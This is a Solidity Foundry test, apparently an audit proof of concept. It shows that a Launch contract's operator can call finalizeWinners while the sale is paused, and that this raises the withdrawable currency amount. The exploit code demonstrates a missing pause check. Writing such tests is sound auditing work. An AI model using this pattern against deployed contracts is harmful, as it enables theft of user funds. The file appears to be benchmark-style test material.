// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_607_L03_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        _setupLaunchGroup();
        _participateUser1();

        // Normal admin config: pause the sale (standard defensive action).
        vm.prank(admin.addr);
        launch.pause();

        // The operator is the attacker here.
        _attacker(operator);

        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;

        uint256 beforeWithdrawable = launch.getWithdrawableAmountByCurrency(address(currency));

        vm.prank(operator);
        bool ok = _bypass(
            "finalizeWinners while paused",
            address(launch),
            abi.encodeCall(Launch.finalizeWinners, (testLaunchGroupId, winners))
        );
        assertTrue(ok, "finalizeWinners should succeed while paused");

        ParticipationInfo memory info = launch.getParticipationInfo(testLaunchParticipationId);
        assertTrue(info.isFinalized, "winner should be finalized while paused");
        uint256 afterWithdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(afterWithdrawable, beforeWithdrawable, "withdrawable amount should increase while paused");
    }

    function _participateUser1() private {
        ParticipationRequest memory request = _createParticipationRequest();
        bytes memory sig = _signRequest(abi.encode(request));
        uint256 amount = _getCurrencyAmount(request.launchGroupId, request.currency, request.tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), amount);
        launch.participate(request, sig);
        vm.stopPrank();
    }
}
